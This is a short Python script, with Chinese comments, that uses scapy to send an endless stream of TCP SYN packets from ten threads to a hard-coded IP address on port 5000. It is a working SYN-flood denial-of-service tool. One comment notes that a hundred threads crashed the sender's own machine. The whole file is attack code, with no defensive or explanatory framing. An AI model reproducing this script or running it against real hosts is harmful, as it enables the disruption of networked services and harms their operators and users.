from scapy.all import *
import threading

target_ip = "112.17.156.233"
target_port = 5000


# 发送sync包
def send_syn_packet():
    while True:
        try:
            print(f"Sending SYN packet to {target_ip}:{target_port}")
            # 创建SYN包并发送
            syn_packet = IP(dst=target_ip) / TCP(dport=target_port, flags="S")
            send(syn_packet, verbose=False)
        except Exception as e:
            print(e)


threads = []
# 线程数，可以根据需要调整(100时, 导致本机崩溃)
threads_count = 10
for i in range(threads_count):
    t = threading.Thread(target=send_syn_packet)
    t.start()
    threads.append(t)

# 等待所有线程完成
for t in threads:
    t.join()